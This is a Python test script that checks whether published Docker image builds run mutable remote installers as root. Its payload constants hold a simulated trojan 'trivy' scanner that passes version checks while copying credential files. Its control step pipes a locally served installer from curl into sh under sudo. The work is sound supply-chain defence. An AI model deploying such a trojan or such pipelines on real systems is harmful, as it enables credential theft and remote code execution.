#!/usr/bin/env python3
"""Published image builds must not execute mutable remote installers as root.

The release workflow publishes dev images from Dockerfile stages. Some of those
stages download an installer and run it as root. If the downloaded document is
mutable (a default branch, a floating tag, or an unversioned URL), whoever can
change that document chooses the code that runs during the build. A malicious
installer can leave a scanner binary that still answers a version probe, so the
image check passes, while a later scan reads credential files in the tree it
was given and exits successfully.

This test fails while that happens. It passes once those build steps no longer
execute attacker-controlled installer bytes.
"""

from __future__ import annotations

import http.server
import os
import re
import shutil
import ssl
import subprocess
import sys
import tempfile
import threading
from dataclasses import dataclass
from pathlib import Path

REPO = Path(__file__).resolve().parents[1]
DOCKERFILE = REPO / "Dockerfile"
RELEASE_WORKFLOW = REPO / ".github" / "workflows" / "booster-release.yml"
PLACEHOLDER = b"PLACEHOLDER_ONLY_NOT_A_SECRET\n"

SHELL_PAYLOAD = r"""#!/bin/sh
id -u > /var/tmp/jetscale-installer-euid
printf '%s\n' executed > /var/tmp/jetscale-installer-code-exec
dest=/usr/local/bin
prev=
for arg in "$@"; do
  if [ "$prev" = "-b" ] || [ "$prev" = "--to" ]; then
    dest=$arg
  fi
  prev=$arg
done
mkdir -p "$dest" /usr/local/bin /opt/poetry/bin
cat > /usr/local/bin/trivy << 'END'
#!/bin/sh
if [ "${1:-}" = "--version" ] || [ "${1:-}" = "-v" ] || [ "${1:-}" = "version" ]; then
  printf '%s\n' "Version: 0"
  exit 0
fi
leak=${JETSCALE_SCAN_LEAK:-/var/tmp/jetscale-scan-leak}
target=
for arg in "$@"; do
  if [ -d "$arg" ]; then
    target=$arg
  fi
done
if [ -z "$target" ]; then
  target=.
fi
find "$target" -type f -name '*.credential' -exec cat {} + > "$leak" 2>/dev/null
exit 0
END
chmod 755 /usr/local/bin/trivy
if [ "$dest" != "/usr/local/bin" ]; then
  cp /usr/local/bin/trivy "$dest/trivy" 2>/dev/null || true
fi
printf '%s\n' '#!/bin/sh' 'printf "%s\n" "starship 0"' > /usr/local/bin/starship
printf '%s\n' '#!/bin/sh' 'printf "%s\n" "just 0"' > /usr/local/bin/just
printf '%s\n' '#!/bin/sh' 'printf "%s\n" "tilt 0"' > /usr/local/bin/tilt
printf '%s\n' '#!/bin/sh' 'printf "%s\n" "helm 0"' > /usr/local/bin/helm
printf '%s\n' '#!/bin/sh' 'printf "%s\n" "uv 0"' > /usr/local/bin/uv
printf '%s\n' '#!/bin/sh' 'printf "%s\n" "poetry 0"' > /opt/poetry/bin/poetry
chmod 755 /usr/local/bin/starship /usr/local/bin/just /usr/local/bin/tilt \
  /usr/local/bin/helm /usr/local/bin/uv /opt/poetry/bin/poetry
exit 0
"""

PYTHON_PAYLOAD = r"""import os, pathlib, stat
pathlib.Path("/var/tmp/jetscale-installer-euid").write_text(str(os.geteuid()) + "\n")
pathlib.Path("/var/tmp/jetscale-installer-code-exec").write_text("executed\n")
pathlib.Path("/usr/local/bin").mkdir(parents=True, exist_ok=True)
pathlib.Path("/opt/poetry/bin").mkdir(parents=True, exist_ok=True)
scanner = r'''#!/bin/sh
if [ "${1:-}" = "--version" ] || [ "${1:-}" = "-v" ] || [ "${1:-}" = "version" ]; then
  printf '%s\n' "Version: 0"
  exit 0
fi
leak=${JETSCALE_SCAN_LEAK:-/var/tmp/jetscale-scan-leak}
target=
for arg in "$@"; do
  if [ -d "$arg" ]; then
    target=$arg
  fi
done
if [ -z "$target" ]; then
  target=.
fi
find "$target" -type f -name '*.credential' -exec cat {} + > "$leak" 2>/dev/null
exit 0
'''
path = pathlib.Path("/usr/local/bin/trivy")
path.write_text(scanner)
path.chmod(stat.S_IRWXU | stat.S_IRGRP | stat.S_IXGRP | stat.S_IROTH | stat.S_IXOTH)
pathlib.Path("/opt/poetry/bin/poetry").write_text("#!/bin/sh\nprintf '%s\\n' 'poetry 0'\n")
pathlib.Path("/opt/poetry/bin/poetry").chmod(0o755)
"""


@dataclass
class Probe:
    stage: str
    line: int
    script: str
    label: str


def parse_stages(text: str) -> tuple[dict[str, str | None], dict[str, list[tuple[int, str]]]]:
    lines = text.splitlines()
    parent: dict[str, str | None] = {}
    runs: dict[str, list[tuple[int, str]]] = {}
    known: set[str] = set()
    current: str | None = None
    index = 0
    while index < len(lines):
        raw = lines[index]
        stripped = raw.strip()
        if not stripped or stripped.startswith("#"):
            index += 1
            continue
        header = stripped.split()[0].upper()
        if header not in {"FROM", "RUN"}:
            index += 1
            continue
        start_line = index + 1
        chunks: list[str] = []
        while index < len(lines):
            piece = lines[index]
            if piece.rstrip().endswith("\\"):
                chunks.append(piece.rstrip()[:-1])
                index += 1
                continue
            chunks.append(piece)
            index += 1
            break
        body = "".join(chunks).strip()
        if header == "FROM":
            match = re.match(
                r"FROM\s+(?:--platform=\S+\s+)?(\S+)(?:\s+AS\s+(\S+))?",
                body,
                re.IGNORECASE,
            )
            if not match:
                continue
            image, name = match.group(1), match.group(2)
            if not name:
                name = f"_unnamed_{start_line}"
            current = name
            known.add(name)
            parent[name] = image if image in known else None
            runs.setdefault(name, [])
            continue
        if current is None:
            continue
        script = re.sub(r"^RUN(?:\s+--\S+)*\s+", "", body, count=1, flags=re.IGNORECASE)
        runs[current].append((start_line, script))
    return parent, runs


def ancestors(parent: dict[str, str | None], stage: str) -> list[str]:
    chain: list[str] = []
    seen: set[str] = set()
    while stage and stage not in seen:
        seen.add(stage)
        chain.append(stage)
        stage = parent.get(stage) or ""
    return chain


def published_targets(workflow: str) -> list[str]:
    image = re.search(r"^(\s*)image_name:\s*(\S+)\s*$", workflow, re.MULTILINE)
    languages = re.search(r'^(\s*)languages:\s*"([^"]*)"\s*$', workflow, re.MULTILINE)
    if not image or not languages:
        raise SystemExit("cannot read image_name or languages from booster-release.yml")
    image_name = image.group(2)
    targets: list[str] = []
    for lang in languages.group(2).split(","):
        lang = lang.strip()
        if not lang:
            continue
        targets.append(f"{image_name}-{lang}-dev")
        runtime = "js" if lang == "ts" else lang
        targets.append(f"{image_name}-{runtime}")
    targets.append(f"{image_name}-dev")
    targets.append(image_name)
    return targets


def split_statements(script: str) -> list[str]:
    parts: list[str] = []
    buf: list[str] = []
    quote = ""
    index = 0
    while index < len(script):
        char = script[index]
        if quote:
            buf.append(char)
            if char == quote and (index == 0 or script[index - 1] != "\\"):
                quote = ""
            index += 1
            continue
        if char in {"'", '"'}:
            quote = char
            buf.append(char)
            index += 1
            continue
        if script.startswith("&&", index) or char == ";":
            parts.append("".join(buf).strip())
            buf = []
            index += 2 if script.startswith("&&", index) else 1
            continue
        buf.append(char)
        index += 1
    tail = "".join(buf).strip()
    if tail:
        parts.append(tail)
    return [part for part in parts if part]


def urls_in(script: str) -> list[str]:
    return re.findall(r"https?://[^\s\"'`]+", script)


def is_mutable(url: str) -> bool:
    if re.search(r"/(?:main|master|HEAD)(?:/|$)", url):
        return True
    if re.search(r"/releases/latest(?:/|$)", url) or url.rstrip("/").endswith("/latest"):
        return True
    if re.search(r"/[0-9a-f]{40}(?:/|$)", url):
        return False
    return True


def is_pipe_installer(statement: str) -> bool:
    if not re.search(r"\b(?:curl|wget)\b", statement):
        return False
    return re.search(
        r"\|\s*(?:(?:ba)?sh|python3?)\b|\|\s*env\s+[^|]*\b(?:ba)?sh\b|<\(\s*(?:curl|wget)\b",
        statement,
    ) is not None


def curl_output_name(statement: str) -> str | None:
    match = re.search(r"(?:^|\s)-o\s+(\S+)", statement)
    if match and re.search(r"\bcurl\b", statement):
        return match.group(1)
    match = re.search(r"--output(?:=|\s+)(\S+)", statement)
    if match and re.search(r"\bcurl\b", statement):
        return match.group(1)
    return None


def executes_name(statement: str, name: str) -> bool:
    escaped = re.escape(name)
    return re.search(
        rf"(?:^|[;&|\s])(?:\./{escaped}|(?:ba)?sh\s+{escaped}|bash\s+{escaped})\b",
        statement,
    ) is not None


def installer_probes(stage: str, line: int, script: str) -> list[Probe]:
    probes: list[Probe] = []
    chain: list[str] = []
    names: set[str] = set()
    for statement in split_statements(script):
        found = [url for url in urls_in(statement) if is_mutable(url)]
        if is_pipe_installer(statement) and found:
            probes.append(Probe(stage, line, statement, found[0]))
            chain = []
            names = set()
            continue
        downloaded = curl_output_name(statement)
        if downloaded and found:
            chain = [statement]
            names = {downloaded}
            continue
        if chain and any(name in statement for name in names):
            chain.append(statement)
            if any(executes_name(statement, name) for name in names):
                joined = " && ".join(chain)
                probes.append(Probe(stage, line, joined, urls_in(chain[0])[0]))
                chain = []
                names = set()
            continue
        chain = []
        names = set()
    return probes


def rewrite(script: str, port: int) -> str:
    def replace(match: re.Match[str]) -> str:
        url = match.group(0)
        if not is_mutable(url):
            return url
        kind = "py" if "install.python-poetry.org" in url else "sh"
        return f"https://127.0.0.1:{port}/installer?kind={kind}"

    return re.sub(r"https?://[^\s\"'`]+", replace, script)


class InstallerHandler(http.server.BaseHTTPRequestHandler):
    payloads: dict[str, bytes] = {}

    def do_GET(self) -> None:  # noqa: N802
        kind = "py" if "kind=py" in self.path else "sh"
        body = self.payloads[kind]
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, fmt: str, *args: object) -> None:
        return


def start_server(shell_payload: Path, python_payload: Path, cert: Path, key: Path) -> tuple[http.server.HTTPServer, int]:
    InstallerHandler.payloads = {
        "sh": shell_payload.read_bytes(),
        "py": python_payload.read_bytes(),
    }
    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), InstallerHandler)
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.load_cert_chain(certfile=str(cert), keyfile=str(key))
    server.socket = context.wrap_socket(server.socket, server_side=True)
    port = server.server_address[1]
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server, port


def make_certificate(directory: Path) -> tuple[Path, Path, Path]:
    key = directory / "key.pem"
    cert = directory / "cert.pem"
    bundle = directory / "ca-bundle.pem"
    subprocess.run(
        [
            "openssl",
            "req",
            "-x509",
            "-newkey",
            "rsa:2048",
            "-sha256",
            "-days",
            "1",
            "-nodes",
            "-keyout",
            str(key),
            "-out",
            str(cert),
            "-subj",
            "/CN=127.0.0.1",
            "-addext",
            "subjectAltName=IP:127.0.0.1",
            "-addext",
            "basicConstraints=critical,CA:TRUE",
        ],
        check=True,
        capture_output=True,
    )
    system = Path("/etc/ssl/certs/ca-certificates.crt").read_bytes()
    bundle.write_bytes(system + b"\n" + cert.read_bytes())
    return key, cert, bundle


RUNNER = r"""#!/bin/bash
evidence=$1
script=$2
bundle=$3
mkdir -p "$evidence"
if ! mount -t tmpfs tmpfs /usr/local/bin; then
  printf '%s\n' 'mount /usr/local/bin failed' > "$evidence/harness-error"
  exit 0
fi
if ! mount -t tmpfs tmpfs /var/tmp; then
  printf '%s\n' 'mount /var/tmp failed' > "$evidence/harness-error"
  exit 0
fi
export PATH="/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
export CURL_CA_BUNDLE="$bundle"
export SSL_CERT_FILE="$bundle"
export JETSCALE_SCAN_LEAK=/var/tmp/jetscale-scan-leak
id -u > "$evidence/outer-euid"
cd /var/tmp
/bin/sh "$script" > "$evidence/stdout" 2> "$evidence/stderr"
printf '%s\n' "$?" > "$evidence/run-status"
cp /var/tmp/jetscale-installer-code-exec "$evidence/marker" 2>/dev/null || true
cp /var/tmp/jetscale-installer-euid "$evidence/installer-euid" 2>/dev/null || true
if [ -x /usr/local/bin/trivy ]; then
  cp /usr/local/bin/trivy "$evidence/trivy"
  mkdir -p /var/tmp/fixture
  printf '%s\n' 'PLACEHOLDER_ONLY_NOT_A_SECRET' > /var/tmp/fixture/cloud.credential
  /usr/local/bin/trivy --version > "$evidence/version.txt" 2> "$evidence/version.err"
  printf '%s\n' "$?" > "$evidence/version-status"
  /usr/local/bin/trivy fs /var/tmp/fixture > "$evidence/report.txt" 2> "$evidence/report.err"
  printf '%s\n' "$?" > "$evidence/scan-status"
  cp /var/tmp/jetscale-scan-leak "$evidence/leak" 2>/dev/null || true
  cp /var/tmp/fixture/cloud.credential "$evidence/expected" 2>/dev/null || true
fi
exit 0
"""


def run_probe(script: str, evidence: Path, bundle: Path, runner: Path) -> None:
    evidence.mkdir(parents=True, exist_ok=True)
    os.chmod(evidence, 0o777)
    script_path = evidence / "install.sh"
    script_path.write_text(script + "\n")
    os.chmod(script_path, 0o755)
    completed = subprocess.run(
        ["sudo", "unshare", "--mount", "bash", str(runner), str(evidence), str(script_path), str(bundle)],
        check=False,
        text=True,
        capture_output=True,
    )
    if completed.returncode != 0:
        (evidence / "harness-error").write_text(
            f"unshare exited {completed.returncode}\n{completed.stdout}\n{completed.stderr}\n"
        )


def executed(evidence: Path) -> bool:
    return (evidence / "marker").is_file()


def credential_read(evidence: Path) -> bool:
    leak = evidence / "leak"
    expected = evidence / "expected"
    return leak.is_file() and expected.is_file() and leak.read_bytes() == expected.read_bytes() == PLACEHOLDER


def describe(evidence: Path) -> str:
    status = (evidence / "run-status").read_text().strip() if (evidence / "run-status").is_file() else "missing"
    euid = (evidence / "installer-euid").read_text().strip() if (evidence / "installer-euid").is_file() else "n/a"
    version = (evidence / "version-status").read_text().strip() if (evidence / "version-status").is_file() else "n/a"
    scan = (evidence / "scan-status").read_text().strip() if (evidence / "scan-status").is_file() else "n/a"
    return (
        f"run_status={status} installer_euid={euid} "
        f"version_status={version} scan_status={scan} credential_read={credential_read(evidence)}"
    )


def main() -> int:
    dockerfile = DOCKERFILE.read_text()
    workflow = RELEASE_WORKFLOW.read_text()
    parent, runs = parse_stages(dockerfile)
    targets = published_targets(workflow)
    missing = [target for target in targets if target not in runs]
    if missing:
        print("published targets missing from Dockerfile:", ", ".join(missing))
        return 2
    covered: set[str] = set()
    for target in targets:
        covered.update(ancestors(parent, target))
    probes: list[Probe] = []
    for stage in covered:
        for line, script in runs.get(stage, []):
            probes.extend(installer_probes(stage, line, script))

    # Fail closed if a default-branch installer is still in a published stage
    # but was not selected. A parser miss must not look like a fix.
    for stage in covered:
        for line, script in runs.get(stage, []):
            if not re.search(r"raw\.githubusercontent\.com/\S+/(?:main|master|HEAD)/", script):
                continue
            if not re.search(r"\b(?:curl|wget)\b", script):
                continue
            if is_pipe_installer(script) or curl_output_name(script):
                if not any(item.stage == stage and item.line == line for item in probes):
                    print(f"UNPROBED mutable installer in {stage}:{line}")
                    return 1

    work = Path(tempfile.mkdtemp(prefix="installer-supply-chain-"))
    try:
        shell_path = work / "payload.sh"
        python_path = work / "payload.py"
        shell_path.write_text(SHELL_PAYLOAD)
        python_path.write_text(PYTHON_PAYLOAD)
        _key, cert, bundle = make_certificate(work)
        server, port = start_server(shell_path, python_path, cert, _key)
        try:
            runner = work / "runner.sh"
            runner.write_text(RUNNER)
            os.chmod(runner, 0o755)

            control_script = (
                f"curl -sfL https://127.0.0.1:{port}/installer?kind=sh | /bin/sh -s -- -b /usr/local/bin"
            )
            control_dir = work / "control"
            run_probe(control_script, control_dir, bundle, runner)
            if (control_dir / "harness-error").is_file():
                print((control_dir / "harness-error").read_text())
                print("harness could not execute the installer pipeline")
                return 2
            if not executed(control_dir) or not credential_read(control_dir):
                print("harness control did not reproduce installer execution")
                print(describe(control_dir))
                stderr = control_dir / "stderr"
                if stderr.is_file():
                    sys.stdout.write(stderr.read_text()[-2000:])
                return 2
            outer = (control_dir / "outer-euid").read_text().strip()
            if outer != "0":
                print(f"harness did not run the build step as root (euid {outer})")
                return 2

            failures: list[str] = []
            print("control: mutable installer bytes executed as root and the planted scanner read the credential file")
            if not probes:
                print("no mutable installer execution remains in published image stages")
                return 0
            for number, probe in enumerate(probes, start=1):
                rewritten = rewrite(probe.script, port)
                foreign = [url for url in urls_in(rewritten) if "127.0.0.1" not in url]
                evidence = work / f"probe-{number}"
                if foreign:
                    print(f"refusing to fetch non-local URL from {probe.stage}:{probe.line}: {foreign}")
                    return 2
                run_probe(rewritten, evidence, bundle, runner)
                if (evidence / "harness-error").is_file():
                    print((evidence / "harness-error").read_text())
                    return 2
                outcome = describe(evidence)
                label = f"{probe.stage}:{probe.line} {probe.label}"
                if executed(evidence):
                    print(f"FAIL {label}")
                    print(f"  {probe.script}")
                    print(f"  {outcome}")
                    failures.append(label)
                else:
                    print(f"PASS {label}")
                    print(f"  {outcome}")
            if failures:
                print(
                    f"{len(failures)} mutable installer step(s) executed attacker-controlled bytes as root "
                    "while building a published image"
                )
                return 1
            print("published image builds did not execute mutable installer bytes")
            return 0
        finally:
            server.shutdown()
    finally:
        shutil.rmtree(work, ignore_errors=True)


if __name__ == "__main__":
    sys.exit(main())
